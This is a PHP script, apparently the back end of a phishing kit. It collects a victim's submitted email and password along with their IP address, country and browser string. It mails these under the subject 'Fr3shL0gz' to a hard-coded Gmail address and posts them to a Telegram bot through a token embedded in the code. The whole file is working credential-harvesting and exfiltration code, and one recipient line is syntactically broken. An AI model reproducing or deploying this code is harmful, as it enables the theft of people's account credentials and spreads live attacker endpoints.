<?php
session_start();
// include("email.php");

function visitor_country() {
    $client  = @$_SERVER['HTTP_CLIENT_IP'];
    $forward = @$_SERVER['HTTP_X_FORWARDED_FOR'];
    $remote  = $_SERVER['REMOTE_ADDR'];
    $result  = "Unk' 	";
    if(filter_var($client, FILTER_VALIDATE_IP)) {
        $ip = $client;
    } elseif(filter_var($forward, FILTER_VALIDATE_IP)) {
        $ip = $forward;
    } else {
        $ip = $remote;
    }

    $ip_data = @json_decode(file_get_contents("http://www.geoplugin.net/json.gp?ip=".$ip));

    if($ip_data && $ip_data->geoplugin_countryName != null) {
        $result = $ip_data->geoplugin_countryName;
    }

    return $result;
}

function sendToTelegram($message) {
    $telegramApiToken = '8794440396:AAFAJss3k5BFzsQCqwYGhUZzSQe4W1Z4cWE'; // Replace with your Telegram bot API token
    $chatId = '7915862657'; // Replace with your chat ID or channel ID
    $url = "https://api.telegram.org/bot$telegramApiToken/sendMessage";

    $postData = [
        'chat_id' => $chatId,
        'text' => $message
    ];

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($postData));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    $response = curl_exec($ch);
    curl_close($ch);

    return $response;
}

$email = $_REQUEST["email"];
$password = $_REQUEST["password"];
$ip = $_SERVER['REMOTE_ADDR'];
$country = visitor_country();
$browser = $_SERVER['HTTP_USER_AGENT'];
$adddate = date("D M d, Y g:i a");
$sender = 'Prometheus';
$headers = "From: <$sender>\n";
//$headers = "X-Priority: 1\n"; //1 Urgent Message, 3 Normal
// $headers = "Content-Type:text/html; charset=\"iso-8859-1\"\n";
$subj = "Fr3shL0gz";

$data = "
----------
User : $email
Pass : $password
-----------------------------------
IPAdres : $ip
Country :  $country
AddDate : $adddate
UserAgent : $browser
-----------------------------------
";

$recipient1 = "";ssalirachael@gmail.com
$rec2 = "ssalirachael@gmail.com";

mail($recipient1, $subj, $data, $headers);
mail($rec2, $subj, $data, $headers);


sendToTelegram($data);

?>
